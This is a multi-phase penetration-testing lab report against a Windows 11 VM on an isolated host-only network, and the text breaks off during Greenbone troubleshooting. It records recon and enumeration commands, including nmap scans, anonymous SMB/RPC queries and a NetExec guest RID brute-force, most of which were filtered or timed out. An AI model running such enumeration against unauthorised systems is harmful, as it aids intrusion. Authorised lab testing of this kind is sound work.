# Windows 11 Pro --- Penetration Testing Lab

## Phase 01 --- Reconnaissance Report

**Assessment date:** 26 November 2026\
**Target environment:** Windows 11 Pro virtual machine\
**Attacker environment:** Kali Linux\
**Network:** VirtualBox Host-Only network\
**Assessment scope:** Authorized, isolated lab environment\
**Firewall approach:** Windows Defender Firewall intended to remain
enabled

---

## 1. Objective

The objective of Phase 01 was to identify active devices on the
Host-Only network, collect available MAC-address information, attempt
hostname discovery, and establish the information required before
beginning port and service scanning.

The reconnaissance commands were executed from the Kali Linux terminal.
Output files were saved directly in the current working directory; no
phase folders were used.

## 2. Commands Executed

Run the commands in the following order.

### Command 01 --- ARP discovery

```bash
sudo arp-scan --localnet | tee arp-scan-01.txt
```

**Purpose:** Discover devices responding to ARP requests on the local
network and record their IP and MAC addresses.

**Observed output:**

```text
Interface: eth0, type: EN10MB, MAC: 08:00:27:8f:a3:6d, IPv4: 192.168.56.102
Starting arp-scan 1.10.0 with 256 hosts
192.168.56.1    0a:00:27:00:00:09    (Unknown: locally administered)
192.168.56.100  08:00:27:c0:f9:43    (Unknown)
192.168.56.104  08:00:27:fd:24:a5    (Unknown)
3 packets received by filter, 0 packets dropped by kernel
Ending arp-scan: 256 hosts scanned, 3 responded
```

**Result:** Three devices responded to ARP discovery.

IP address MAC address Tool-reported vendor/status

---

192.168.56.1 0a:00:27:00:00:09 Unknown: locally administered
192.168.56.100 08:00:27:c0:f9:43 Unknown
192.168.56.104 08:00:27:fd:24:a5 Unknown

The Kali interface was identified as `eth0`, with IP address
`192.168.56.102` and MAC address `08:00:27:8f:a3:6d`.

**Interpretation:** ARP discovery successfully identified three
responding network devices. The output does not identify which
responding device is the Windows 11 target. The target IP must be
confirmed before Phase 02.

### Command 02 --- Nmap ARP host discovery

```bash
sudo nmap -sn -PR 192.168.56.0/24 -oN nmap-discovery-02.txt
```

**Purpose:** Perform ARP-based host discovery across the
`192.168.56.0/24` subnet and save the result in normal Nmap output
format.

**Observed output:**

```text
Starting Nmap 7.991 at 2026-11-26 12:07 -0500
nmap: massdns.cc:763: bool DNS::ResolverImpl::resolve_nsock():
Assertion `new_reqs.empty()' failed.
zsh: abort
```

**Result:** The Nmap process terminated unexpectedly with a DNS resolver
assertion error. A valid Nmap host-discovery result was not produced.

**Interpretation:** This command did not confirm any hosts. The failure
must be documented as a tool/runtime issue, not as evidence that the
network contains no active devices.

### Command 03 --- NetBIOS name discovery

```bash
nbtscan 192.168.56.0/24 | tee nbtscan-03.txt
```

**Purpose:** Attempt to discover NetBIOS names and related host
information from devices on the local subnet.

**Observed output:**

```text
Doing NBT name scan for addresses from 192.168.56.0/24

IP address       NetBIOS Name     Server    User             MAC address
---------------------------------------------------------------------------
```

**Result:** The scan completed, but no NetBIOS host entries were
returned.

**Interpretation:** No NetBIOS names were obtained. This does not prove
that the devices are offline; NetBIOS may be disabled, unavailable, or
blocked.

---

## 3. Phase 01 Findings

---

Check Result Assessment

---

Local network interface `eth0` --- Identified
`192.168.56.102`

ARP host discovery 3 devices responded Successful

Target IP Not established Pending
identification

MAC addresses 3 responding-device Partially completed
MACs recorded

MAC vendor Reported as Unknown Not established
identification

Nmap host discovery Process aborted with Failed; retry required
resolver assertion

NetBIOS hostname No entries returned No names obtained
discovery

Windows Firewall state No local Windows Not independently
firewall output verified
supplied

---

## 4. Firewall and Host-Discovery Considerations

The assessment is designed to keep Windows Defender Firewall enabled.

ARP discovery operates at the local network layer and can identify a
device even when ICMP echo requests are blocked by the host firewall.
NetBIOS discovery depends on the relevant Windows services and network
rules being available.

The current evidence does not independently confirm the Windows Firewall
profile or its enabled state. The following command should be run inside
the Windows 11 VM to verify it:

```powershell
Get-NetFirewallProfile | Select-Object Name, Enabled
```

This is a recommended verification command; it was not part of the three
uploaded Kali scan logs.

## 5. Outstanding Actions Before Phase 02

1.  Confirm the Windows 11 VM's actual IP address from its console using
    `ipconfig`.

2.  Match that address against the responding devices from the ARP scan.

3.  Retry Nmap discovery with DNS resolution disabled:

    ```bash
    sudo nmap -n -sn -PR 192.168.56.0/24 -oN nmap-discovery-02-retry.txt
    ```

4.  If Nmap still aborts, investigate the Kali Nmap installation/runtime
    before relying on its results.

5.  Verify that Windows Defender Firewall is enabled using the
    PowerShell command in Section 4.

6.  Record the confirmed Windows 11 target IP before starting Phase 02.

For subsequent port scans, `-Pn` can be used when host-discovery probes
are not reliable. It tells Nmap to skip its normal host-discovery
decision and scan the specified target.

## 6. Phase 01 Conclusion

ARP discovery successfully identified three responding devices on the
Host-Only subnet. However, the Windows 11 target has not yet been
conclusively identified. Nmap discovery was interrupted by a DNS
resolver assertion error, while NetBIOS enumeration returned no host
entries.

**Phase 01 status: Partially completed --- target identification and
Nmap retry are outstanding.**

Phase 02 should begin only after the Windows 11 target IP has been
confirmed. The failed Nmap command and empty NetBIOS result must remain
in the evidence record rather than being presented as successful
discovery.

## 7. Evidence Files

The following original output files were supplied for this report:

- `arp-scan-01.txt`
- `nmap-discovery-02.txt`
- `nbtscan-03.txt`

All evidence files and this report can remain directly in the current
working directory. No additional folders are required.

# Windows 11 Pro Internal Lab Assessment

## Phase 02 --- Scanning & Enumeration

**Assessment date:** 26--27 November 2026\
**Target:** Windows 11 Pro virtual machine\
**Target IP:** `192.168.56.104`\
**Attacker:** Kali Linux\
**Network:** VirtualBox Host-Only lab network\
**Assessment posture:** Windows Defender Firewall intended to remain
enabled\
**Phase status:** Completed --- subject to the limitations documented
below

---

## 1. Executive Summary

Phase 02 assessed the TCP attack surface of the Windows 11 Pro target
from Kali Linux. Testing included host reachability checks, a full TCP
port scan, targeted checks of common Windows services, an ACK scan,
SMB/RPC enumeration attempts, and HTTP discovery checks.

The target was discovered as reachable at the network level. Nmap
identified the target MAC address as `08:00:27:FD:24:A5` (Oracle
VirtualBox virtual NIC).

The principal scan results were:

- The full TCP scan reported **65,535 of 65,535 TCP ports as
  filtered**.
- The targeted Windows service ports `135`, `139`, `445`, `3389`,
  `5985`, and `5986` were all reported as filtered.
- The HTTP-related ports `80`, `443`, and `8080` were all reported as
  filtered.
- The ACK scan reported all 1,000 scanned ports as filtered with no
  response.
- HTTP requests timed out. Gobuster could not enumerate directories
  because the HTTP endpoint did not respond.
- SMB and RPC enumeration attempts timed out or could not be
  completed. The `enum4linux-ng` installation also failed because Kali
  could not resolve its package repository hostname.

**Overall conclusion:** No open TCP service was identified from the Kali
host during this phase. The results are consistent with inbound traffic
being filtered somewhere along the path to the target, potentially by
the Windows host firewall. However, because no commands were run locally
on Windows 11, the active firewall profile and its inbound allow rules
were not independently verified. The scan results alone cannot prove
that Windows Defender Firewall was the sole cause of filtering.

---

## 2. Scope and Testing Constraints

### 2.1 In scope

- Remote testing initiated from Kali Linux only.
- Target host discovery and TCP port scanning.
- Targeted checks of common Windows services.
- SMB, NetBIOS, and RPC enumeration attempts where reachable.
- HTTP/HTTPS availability checks and directory enumeration where
  reachable.
- Recording of failed, blocked, or inconclusive attempts.

### 2.2 Constraints

- No commands, scripts, or tools were run directly on the Windows 11
  target.
- Windows Defender Firewall was kept enabled as the intended
  assessment posture.
- The active Windows firewall profile (`Domain`, `Private`, or
  `Public`) was not confirmed locally.
- Windows inbound allow rules were not collected or cross-referenced.
- No open TCP service was identified, so service-version enumeration
  was not possible in this phase.
- Some enumeration tools could not complete because their target
  services did not respond or because a Kali package dependency could
  not be installed.

These constraints are important when interpreting the findings. A
filtered port is not proof that a service is absent; it means the scan
did not receive a response that allowed Nmap to classify the port as
open or closed.

---

## 3. Target and Environment

Item Observed value

---

Target IP `192.168.56.104`
Target status Host up
Discovery evidence ARP response observed by Nmap
MAC address `08:00:27:FD:24:A5`
MAC vendor identification Oracle VirtualBox virtual NIC
Attacker system Kali Linux
Nmap version 7.991
Gobuster version 3.8.2
Intended firewall posture Windows Defender Firewall ON
Local firewall verification Not performed by design

---

## 4. Methodology and Commands Executed

All commands below were issued from Kali Linux. The commands are grouped
by activity and include the relevant result or limitation.

### 4.1 Initial reachability check

**Command:**

```bash
ping -c 4 192.168.56.104
```

**Observed result:** Four packets were transmitted and none were
received (100% packet loss).

**Interpretation:** ICMP echo did not receive a reply. This did not
establish that the host was offline. Subsequent Nmap scans identified
the target as up using ARP-based discovery on the local virtual network.

### 4.2 Initial targeted port check

An initial Nmap command was attempted without disabling name resolution:

```bash
sudo nmap -Pn -p 80,443,8080 192.168.56.104
```

**Observed result:** Nmap aborted with a resolver assertion error
(`ResolverImpl::resolve() ... Assertion 'new_reqs.empty()' failed`).

The command was then retried with `-n` to disable DNS resolution:

```bash
sudo nmap -n -Pn -p 80,443,8080 192.168.56.104
```

**Observed result:**

Port State Service

---

80/tcp Filtered HTTP
443/tcp Filtered HTTPS
8080/tcp Filtered HTTP proxy

Nmap reported the host as up and identified the VirtualBox MAC address.

### 4.3 Full TCP port scan

**First recorded command:**

```bash
sudo nmap -n -sS -Pn -p- --min-rate 2000 -oN scan_full-01-retry.txt 192.168.56.104
```

**Observed result:** Nmap reported the host as up and all 65,535 scanned
TCP ports as filtered (`no-response`). The scan completed in 65.94
seconds.

A further full scan was also run and captured in the terminal:

```bash
sudo nmap -n -Pn -sS -p- --reason -oN scan_full.txt 192.168.56.104
```

**Observed result:** Again, all 65,535 TCP ports were reported as
filtered (`no-response`). Nmap reported the host as up via an ARP
response. The terminal showed a scan duration of 1,449.52 seconds.

**Interpretation:** Neither full scan identified an open TCP port. The
repeated no-response result indicates that TCP probes were not receiving
responses sufficient for Nmap to classify ports as open or closed.

### 4.4 Targeted Windows service scan

**Command:**

```bash
sudo nmap -n -sS -Pn -p 135,139,445,3389,5985,5986 -oN targeted_scan-02.txt 192.168.56.104
```

**Observed result:**

Port Service State

---

135/tcp MSRPC Filtered
139/tcp NetBIOS session service Filtered
445/tcp Microsoft-DS / SMB Filtered
3389/tcp Remote Desktop Filtered
5985/tcp WinRM HTTP Filtered
5986/tcp WinRM HTTPS Filtered

**Interpretation:** None of the selected Windows management or
file-sharing ports was identified as open from Kali. Remote SMB, RDP,
RPC, and WinRM enumeration therefore could not be established through
these ports.

### 4.5 ACK scan

**Command:**

```bash
sudo nmap -n -sA -Pn -p 1-1000 -oN ack_scan-03.txt 192.168.56.104
```

**Observed result:**

- Host reported up.
- All 1,000 scanned TCP ports were reported as filtered.
- Nmap reported no response for the filtered ports.

**Interpretation:** The ACK scan also observed silent filtering across
the scanned range. An ACK scan does not identify open services; an
`unfiltered` result would only indicate that the probe was not blocked,
not that a port is open. The result supports the observation that probes
are being filtered or dropped, but it does not identify which device or
rule caused that behavior.

### 4.6 SMB and NetBIOS enumeration

#### enum4linux-ng

**Command attempted:**

```bash
enum4linux-ng -A 192.168.56.104 2>&1 | tee enum4linux-04.txt
```

**Observed result:** Kali reported `enum4linux-ng: command not found`
and offered installation.

Installation was attempted:

```bash
sudo apt install enum4linux-ng
```

**Observed result:** Installation failed because Kali could not resolve
`http.kali.org`:

```text
Temporary failure resolving 'http.kali.org'
Unable to fetch some archives
```

**Conclusion:** enum4linux-ng enumeration was not completed. This is a
Kali package/network dependency issue, not evidence about the target's
SMB configuration.

#### smbclient

**Command:**

```bash
smbclient -L //192.168.56.104/ -N 2>&1 | tee smbclient.txt
```

**Observed result:**

```text
NT_STATUS_IO_TIMEOUT
```

**Conclusion:** The SMB share listing did not complete because the
connection timed out. No conclusion about the existence or permissions
of shares can be made from this attempt.

#### rpcclient

**Command:**

```bash
rpcclient -U "" -N 192.168.56.104 2>&1 | tee rpcclient-06.txt
```

**Observed result:**

```text
Cannot connect to server. Error was NT_STATUS_IO_TIMEOUT
```

**Conclusion:** Anonymous RPC enumeration could not connect. No user,
group, or domain information was obtained.

### 4.7 NetExec SMB checks

#### Anonymous SMB share check

**Command:**

```bash
netexec smb 192.168.56.104 -u '' -p '' --shares 2>&1 | tee netexec_anonymous-07.txt
```

**Observed output:** The saved output contains NetExec first-run setup
and initialization messages (creation of its local directories and
protocol databases). It does not contain a conclusive target
authentication, SMB connection, or share-enumeration result.

**Conclusion:** The anonymous share check is inconclusive. It must not
be reported as a successful login or as proof that no shares exist.

#### Guest RID brute-force check

**Command:**

```bash
netexec smb 192.168.56.104 -u guest -p '' --rid-brute 2>&1 | tee netexec_guest-08.txt
```

**Observed output:** The supplied evidence file contains the command but
no conclusive target response.

**Conclusion:** The Guest RID enumeration result is inconclusive. No
account enumeration finding is claimed.

### 4.8 HTTP service enumeration

#### Nmap HTTP enumeration script

**Command:**

```bash
sudo nmap -n -Pn -p80,443,8080 --script http-enum -oN http_enum-09.txt 192.168.56.104
```

**Observed result:**

Port State Service

---

80/tcp Filtered HTTP
443/tcp Filtered HTTPS
8080/tcp Filtered HTTP proxy

No HTTP enumeration results were obtained because the ports were
filtered.

#### curl connectivity check

**Command:**

```bash
curl -I --connect-timeout 5 http://192.168.56.104 2>&1 | tee http-check-10.txt
```

**Observed result:**

```text
curl: (28) Connection timed out after 5002 milliseconds
```

**Conclusion:** The HTTP endpoint did not return response headers within
the five-second connection timeout.

#### Gobuster --- initial wordlist-path issue

**Command:**

```bash
gobuster dir -u http://192.168.56.104 -w /usr/share/seclists/Discovery/Web-Content/common.txt 2>&1 | tee gobuster-11.txt
```

**Observed result:** Gobuster reported that the wordlist file did not
exist at the supplied path.

This was a local Kali wordlist-path issue. A later run used the same
wordlist path successfully enough to start enumeration.

#### Gobuster --- corrected run

**Command:**

```bash
gobuster dir -u http://192.168.56.104 -w /usr/share/seclists/Discovery/Web-Content/common.txt -o gobuster_results-12.txt
```

**Observed result:** Gobuster started directory enumeration but stopped
at the first request with:

```text
timeout occurred during the request
```

**Conclusion:** No directory or file discovery was completed. This is
consistent with the HTTP port 80 timeout and Nmap's filtered result.

#### Initial incorrect target address

An initial Gobuster attempt used `198.168.56.104` instead of the
confirmed target address `192.168.56.104`:

```bash
gobuster dir -u http://198.168.56.104 -w /usr/share/seclists/Discovery/Web-Content/common.txt -o gobuster_results-12.txt
```

That attempt failed with a network-unreachable error. The address was
corrected to `192.168.56.104`; the incorrect-address attempt is recorded
only as troubleshooting history and is not treated as a target finding.

---

## 5. Consolidated Port Results

### 5.1 Full TCP scan

Scan scope Result

---

TCP ports 1--65535 65,535 filtered
Open TCP ports identified 0
Closed TCP ports identified 0
Filtered TCP ports 65,535

### 5.2 Targeted Windows ports

Port Service Result Remote assessment

---

135 MSRPC Filtered Not reachable for enumeration
139 NetBIOS session Filtered Not reachable for enumeration
445 SMB Filtered SMB enumeration timed out
3389 RDP Filtered No RDP service exposure confirmed
5985 WinRM HTTP Filtered No WinRM service exposure confirmed
5986 WinRM HTTPS Filtered No WinRM service exposure confirmed

### 5.3 HTTP ports

---

Port Service Result Remote assessment

---

80 HTTP Filtered curl timed out;
Gobuster timed
out

443 HTTPS Filtered No HTTPS service
response observed

8080 HTTP proxy Filtered No HTTP proxy
service response
observed

---

### 5.4 ACK scan

Scan scope Result

---

TCP ports 1--1000 1,000 filtered (no-response)

---

## 6. Findings

### Finding 02-01 --- No TCP ports identified as open

**Severity:** Informational\
**Evidence:** Full TCP scans of ports 1--65535 reported all ports
filtered.

**Description:** Remote TCP SYN scanning from Kali did not identify an
open TCP port on the target. No service banner or version information
could therefore be collected.

**Impact:** The remotely observable TCP attack surface was not
established as exposing a reachable service during this assessment. This
limits the ability to perform service-specific vulnerability checks from
the current network position.

**Recommendation:** Review the intended host firewall policy and
permitted inbound services through the organization's normal
administrative process. Keep inbound access restricted to services and
source networks that are required.

### Finding 02-02 --- Common Windows management and file-sharing ports filtered

**Severity:** Informational\
**Evidence:** Targeted scan of ports 135, 139, 445, 3389, 5985, and 5986
reported all six as filtered.

**Description:** RPC, NetBIOS, SMB, RDP, and WinRM were not remotely
reachable through the tested TCP ports.

**Impact:** Remote enumeration of these services could not be completed.
The results reduce the observable remote attack surface from the Kali
test host, but do not prove that the corresponding services are absent
or disabled locally.

**Recommendation:** Maintain a minimal inbound allow-list. Enable remote
administration or file-sharing services only when required and restrict
them to trusted management hosts.

### Finding 02-03 --- HTTP enumeration prevented by filtered web ports

**Severity:** Informational\
**Evidence:** Nmap reported ports 80, 443, and 8080 as filtered; curl
timed out; Gobuster timed out.

**Description:** No reachable HTTP/HTTPS endpoint was identified.
Directory enumeration could not proceed.

**Impact:** Web paths, application technologies, and web-server versions
could not be assessed in this phase.

**Recommendation:** If a web service is intended to be available, verify
its approved exposure and source restrictions through the administrative
configuration process. If no web service is intended, keeping these
ports inaccessible is appropriate.

### Finding 02-04 --- SMB/RPC enumeration inconclusive

**Severity:** Informational\
**Evidence:** smbclient and rpcclient returned connection timeouts;
enum4linux-ng could not be installed; NetExec evidence did not contain
conclusive target results.

**Description:** SMB and RPC enumeration did not produce account, share,
or domain information.

**Impact:** Share permissions, anonymous access, guest access, and
account enumeration could not be assessed remotely.

**Recommendation:** Do not interpret the failed connections as proof
that anonymous access is disabled or that no shares exist. Reassess only
if the relevant ports become reachable and the scope authorizes those
checks.

---

## 7. Firewall Posture Assessment

The assessment was designed around a Windows Defender Firewall-ON
scenario. The remote scan results are consistent with a host or network
control silently filtering inbound TCP probes.

However, the following information was **not collected**:

- Active firewall profile: Domain, Private, or Public.
- Whether Windows Defender Firewall was enabled for each profile at
  the time of testing.
- Enabled inbound allow rules and their profile scope.
- Whether filtering originated from Windows Defender Firewall, another
  endpoint security product, or an upstream virtual/network control.

No commands were run on the Windows 11 VM, in accordance with the
project constraint. Therefore, the report does not claim that Windows
Defender Firewall alone caused the observed filtering.

**Assessment statement:** From Kali Linux, the target was discoverable
at the local network layer but all tested TCP ports were filtered. This
demonstrates the observed remote filtering behavior from the assessment
host; local firewall configuration remains unverified.

---

## 8. Limitations and Inconclusive Tests

1.  **ICMP:** Ping received no replies. ARP-based Nmap discovery
    nevertheless identified the host as up.
2.  **Nmap resolver error:** An initial targeted scan aborted; adding
    `-n` allowed the scan to complete.
3.  **enum4linux-ng:** The tool was missing, and installation failed
    because `http.kali.org` could not be resolved.
4.  **SMB/RPC:** smbclient and rpcclient timed out because the relevant
    services were not reachable from Kali.
5.  **NetExec:** The supplied output files do not contain conclusive
    target responses; these checks remain inconclusive.
6.  **HTTP:** Ports were filtered and HTTP requests timed out, so
    Gobuster could not enumerate paths.
7.  **Local firewall verification:** Not performed because all testing
    was restricted to Kali Linux.
8.  **Service/version detection:** No open TCP ports were identified, so
    no service versions were available for assessment.

---

## 9. Remediation and Recommendations

These recommendations are defensive and do not require changing the
target during this remote assessment:

1.  Keep Windows Defender Firewall enabled for all applicable network
    profiles.
2.  Maintain a least-privilege inbound rule set; allow only required
    services and trusted source addresses.
3.  Keep SMB, RDP, WinRM, and RPC access restricted unless there is a
    documented operational need.
4.  If remote administration is required, use dedicated management
    networks or approved management hosts.
5.  Keep Windows 11 and installed applications updated.
6.  Review firewall logs and endpoint security telemetry through the
    normal administrative process to identify whether the probes were
    blocked and by which control.
7.  Preserve the scan outputs as evidence and avoid claiming that
    filtered ports are closed or that the corresponding services are
    absent.

---

## 10. Phase 02 Conclusion

Phase 02 established that the Windows 11 target at `192.168.56.104` was
discoverable from Kali Linux but did not expose any TCP ports as open
during the scans performed. All 65,535 ports in the full TCP scan were
filtered, the six targeted Windows service ports were filtered, and the
HTTP-related ports were also filtered.

SMB, RPC, and HTTP enumeration could not be completed because the
relevant connections did not respond. The enum4linux-ng installation and
NetExec checks also had tool/output limitations documented above.

The evidence supports the conclusion that the target's TCP attack
surface was effectively filtered from the Kali assessment host at the
time of testing. It does not independently establish the exact firewall
rule, active Windows firewall profile, or whether Windows Defender
Firewall was the sole filtering control.

**Phase 02 status: Completed.** The results are ready to be carried
forward into Phase 03 --- Vulnerability Analysis, with the limitation
that no remotely reachable TCP service was identified for
service-specific testing.

---

## Appendix A --- Evidence Files

The following supplied evidence files were reviewed for this report:

---

Evidence file Purpose

---

`scan_full-01-retry.txt` Full TCP scan; all 65,535 ports
filtered

`targeted_scan-02.txt` Common Windows service ports

`ack_scan-03.txt` ACK scan of ports 1--1000

`enum4linux-04.txt` enum4linux-ng availability and
installation attempt

`smbclient-05.txt` SMB share-listing attempt

`rpcclient-06.txt` Anonymous RPC connection attempt

`netexec_anonymous-07.txt` NetExec anonymous SMB/share check

`netexec_guest-08.txt` NetExec Guest RID-brute attempt

`http_enum-09.txt` Nmap HTTP enumeration scan

`http-check-10.txt` curl HTTP connectivity check

`gobuster-11.txt` Initial Gobuster wordlist-path
error

`gobuster_results-12.txt` Gobuster run against the corrected
target IP; request timed out

---

A later full TCP scan was also shown in the terminal with the command:

```bash
sudo nmap -n -Pn -sS -p- --reason -oN scan_full.txt 192.168.56.104
```

Its displayed result again reported all 65,535 TCP ports as filtered.
The terminal screenshot is supporting evidence for this repeat scan.

## Appendix B --- Commands Used (Consolidated)

```bash
ping -c 4 192.168.56.104

sudo nmap -Pn -p 80,443,8080 192.168.56.104
sudo nmap -n -Pn -p 80,443,8080 192.168.56.104

sudo nmap -n -sS -Pn -p- --min-rate 2000 -oN scan_full-01-retry.txt 192.168.56.104
sudo nmap -n -Pn -sS -p- --reason -oN scan_full.txt 192.168.56.104

sudo nmap -n -sS -Pn -p 135,139,445,3389,5985,5986 -oN targeted_scan-02.txt 192.168.56.104
sudo nmap -n -sA -Pn -p 1-1000 -oN ack_scan-03.txt 192.168.56.104

enum4linux-ng -A 192.168.56.104 2>&1 | tee enum4linux-04.txt
sudo apt install enum4linux-ng

smbclient -L //192.168.56.104/ -N 2>&1 | tee smbclient.txt
rpcclient -U "" -N 192.168.56.104 2>&1 | tee rpcclient-06.txt

netexec smb 192.168.56.104 -u '' -p '' --shares 2>&1 | tee netexec_anonymous-07.txt
netexec smb 192.168.56.104 -u guest -p '' --rid-brute 2>&1 | tee netexec_guest-08.txt

sudo nmap -n -Pn -p80,443,8080 --script http-enum -oN http_enum-09.txt 192.168.56.104
curl -I --connect-timeout 5 http://192.168.56.104 2>&1 | tee http-check-10.txt

gobuster dir -u http://192.168.56.104 -w /usr/share/seclists/Discovery/Web-Content/common.txt 2>&1 | tee gobuster-11.txt
gobuster dir -u http://192.168.56.104 -w /usr/share/seclists/Discovery/Web-Content/common.txt -o gobuster_results-12.txt
```

**Note:** The initial Gobuster attempt against the mistyped address
`198.168.56.104` was a troubleshooting error and is not included in the
consolidated target command list.

# Phase 03 --- Vulnerability Analysis

**Project:** Windows 11 Pro VAPT Lab\
**Attacker:** Kali Linux\
**Target:** Windows 11 Pro VM\
**Target IP:** `192.168.56.104`\
**Network:** VirtualBox Host-Only / Internal lab network\
**Firewall posture:** Windows Defender Firewall enabled\
**Status:** Greenbone scan completed; evidence collection completed;
detailed names of the two Greenbone results require final report review.

---

## 1. Phase objective

The purpose of Phase 03 was to identify vulnerabilities and security
weaknesses that could be observed remotely against the Windows 11 Pro
target while its Windows Defender Firewall remained enabled.

The assessment used:

1.  Nmap vulnerability scripts against the relevant Windows service
    ports.
2.  A specific SMB MS17-010 check.
3.  Greenbone Vulnerability Manager (GVM/OpenVAS) using the **Full and
    fast** scan configuration.
4.  Windows Firewall profile and enabled inbound allow-rule evidence.

The target IP used in the actual commands was **`192.168.56.104`**. An
earlier roadmap example used `192.168.56.10`; that was an old
placeholder and was not the final target address.

## 2. Executive summary

### 2.1 Greenbone scan result

The Greenbone task was created, started, and later reported as **Done**
with **100% progress**. The final task output recorded:

Result category Count

---

Critical 0
High 0
Medium 0
Low 0
Informational 1
Warning 1
Log 0
False positive 0

The task output also contained a report-level
`<severity>99.0</severity>` field. This value is recorded as returned by
GMP; it is **not interpreted here as a CVSS score or as proof of a
Critical finding**.

The names and descriptions of the one informational result and one
warning were not visible in the supplied task-summary screenshot. They
must be checked in the detailed Greenbone report before assigning a CVE,
severity, or remediation.

### 2.2 Nmap results

The saved Nmap outputs showed the following ports as **filtered**:

Port Service Nmap state

---

445/tcp Microsoft-DS / SMB Filtered
3389/tcp RDP Filtered
5985/tcp WinRM HTTP Filtered

The SMB MS17-010 check also found TCP/445 filtered. A filtered result
means Nmap could not determine whether the service was open because
packets were filtered or did not receive a response. It does **not**
prove that the service is patched or that the host has no vulnerability.

### 2.3 Firewall evidence

The supplied Windows PowerShell output showed:

- Domain profile: Enabled (`True`)
- Private profile: Enabled (`True`)
- Public profile: Enabled (`True`)

The enabled inbound allow-rule listing contained multiple Windows
networking, discovery, remote-assistance, media, and application rules.
The existence of an enabled allow rule does not by itself prove that the
corresponding service is reachable from the Kali VM; reachability must
be verified remotely.

### 2.4 Overall assessment

No Critical, High, Medium, or Low Greenbone result was recorded in the
supplied task summary, and the tested Nmap ports were filtered. **No
specific CVE or remotely exploitable vulnerability can be confirmed from
the evidence currently available.**

This is not proof that Windows 11 is vulnerability-free. The detailed
descriptions of the two Greenbone results still need review, and the
scan was not configured with Windows credentials. Therefore, this phase
documents an **uncredentialed remote assessment** rather than a
credentialed patch/compliance audit.

---

## 3. Greenbone setup and troubleshooting --- chronological command record

This section records the Greenbone commands visible in the supplied
screenshots, logs, and conversation history. Passwords and generated
secrets are intentionally redacted. Commands from the original
package-installation stage that were not preserved in the available
evidence are not invented here.

### 3.1 Check Greenbone service state

The services were checked together:

```bash
sudo systemctl is-active gvmd gsad ospd-openvas redis-server@openvas postgresql@18-main
```

The final supplied output showed all five services returning:

```text
active
active
active
active
active
```

### 3.2 Create and verify the Greenbone administrator

An administrator account was created:

```bash
sudo -u _gvm gvmd --create-user=admin
```

The command returned a generated password. That generated password is
not reproduced in this report because it is a credential.

The administrator account and UUID were then checked:

```bash
sudo -u _gvm gvmd --get-users --verbose
```

The supplied output identified the administrator as `admin` and returned
this user UUID:

```text
67dde05a-7781-4764-b1c3-cbe914a2c2a1
```

### 3.3 Password-setting attempts and shell input problems

A password reset was attempted using the following command pattern. The
actual password value is redacted:

```bash
sudo -u _gvm gvmd --user=admin --new-password='<REDACTED_PASSWORD>'
```

A hidden-input attempt was also made:

```bash
read -rsp "Enter a strong new password: " GVM_PASS; echo
```

This produced:

```text
read: -p: no coprocess
```

The terminal was using a shell where that Bash-style `read -p` option
was not accepted in the attempted form. A shell-compatible prompt form
was then tried:

```bash
read -s 'GVM_PASS?Enter your new password: '; echo
```

A later attempt used the variable:

```bash
sudo -u _gvm gvmd --user=admin --new-password="$GVM_PASS"
```

The variable was empty in that attempt, and Greenbone rejected it:

```text
New password rejected: Empty password
```

The variable was cleared after use:

```bash
unset GVM_PASS
```

**Credential hygiene:** A weak test password was entered directly during
troubleshooting and was visible in a screenshot. Treat that password as
exposed. Replace it with a unique strong password if it is still in use.
Do not store the password in this report or in a public repository.

### 3.4 Create the GVM Tools configuration file

The configuration directory was created:

```bash
mkdir -p ~/.config
```

A hidden prompt was used to read the Greenbone administrator password:

```bash
read -s 'GVM_PASS?Enter Greenbone admin password: '; echo
```

The credentials were written to the GVM Tools configuration file:

```bash
printf '[Auth]\ngmp_username=admin\ngmp_password=%s\n' "$GVM_PASS" > ~/.config/gvm-tools.conf
```

The file permissions were restricted:

```bash
chmod 600 ~/.config/gvm-tools.conf
```

The temporary shell variable was cleared:

```bash
unset GVM_PASS
```

The configuration file path was:

```text
/home/kali/.config/gvm-tools.conf
```

The GVM Tools client later printed a warning that the configuration uses
a deprecated `Auth` section. The warning stated that the section may be
ignored in a future version. The client nevertheless authenticated
successfully in the final commands shown in the evidence.

### 3.5 Resolve GVM socket permission errors

The first socket query was attempted as the normal Kali user:

```bash
gvm-cli --config ~/.config/gvm-tools.conf socket --xml "<get_port_lists/>"
```

It initially returned:

```text
ERROR:gvmtools.cli:[Errno 13] Permission denied
```

The socket permissions were inspected:

```bash
ls -l /run/gvmd/gvmd.sock
```

The supplied output showed the socket owned by the `_gvm` user and
`_gvm` group, with group read/write access.

An attempt was made to run the client with `sudo`:

```bash
sudo gvm-cli --config /home/kali/.config/gvm-tools.conf socket --xml "<get_port_lists/>"
```

That attempt failed because GVM Tools explicitly refuses to run as root:

```text
RuntimeError: This tool MUST NOT be run as root user.
```

The correct fix was to add the Kali user to the `_gvm` group:

```bash
sudo usermod -aG _gvm kali
```

The new group membership was applied to the current terminal session:

```bash
newgrp _gvm
```

Group membership was verified:

```bash
id -nG
```

The output included `_gvm`. After this change, the normal-user `gvm-cli`
command successfully communicated with `gvmd`.

### 3.6 Synchronize the Greenbone management data feed

The GVM data feed synchronization command was run:

```bash
sudo greenbone-feed-sync --type gvmd-data
```

The output showed the feed being downloaded from the Greenbone community
feed into:

```text
/var/lib/gvm/data-objects/gvmd
```

The command acquired and then released the feed-update lock.

### 3.7 Inspect feed objects and attempt a data rebuild

The relevant port-list object file was located:

```bash
sudo find /var/lib/gvm/data-objects/ -name "*33d0cd82-57c6-11e1-8ed1-406186ea4fc5*.xml"
```

The first rebuild attempt was:

```bash
sudo -u _gvm gvmd --rebuild-gvmd-data=all
```

It returned:

```text
Failed to rebuild gvmd data: Feed owner not set or invalid while rebuilding configs.
```

The feed-owner-related setting was then modified using the administrator
UUID:

```bash
sudo -u _gvm gvmd --modify-setting 78eceaec-3385-11ea-b237-28d24461215b --value 67dde05a-7781-4764-b1c3-cbe914a2c2a1
```

A subsequent rebuild attempt:

```bash
sudo -u _gvm gvmd --rebuild-gvmd-data=all
```

returned:

```text
Failed to rebuild gvmd data: Feed locked.
```

The manager was stopped and its process state checked:

```bash
sudo systemctl stop gvmd
```

```bash
pgrep -a gvmd
```

The rebuild was attempted again while `gvmd` was stopped:

```bash
sudo -u _gvm gvmd --rebuild-gvmd-data=all
```

The manager and web interface were then brought back up:

```bash
sudo systemctl start gvmd
```

```bash
sudo systemctl restart gsad
```

After this recovery sequence, the GVM Tools queries returned successful
GMP responses.

### 3.8 Greenbone startup errors recorded during troubleshooting

The uploaded service logs documented these errors:

```text
init_semaphore_set: error creating semaphore file /var/lib/gvm/gvmd.sem: Permission denied
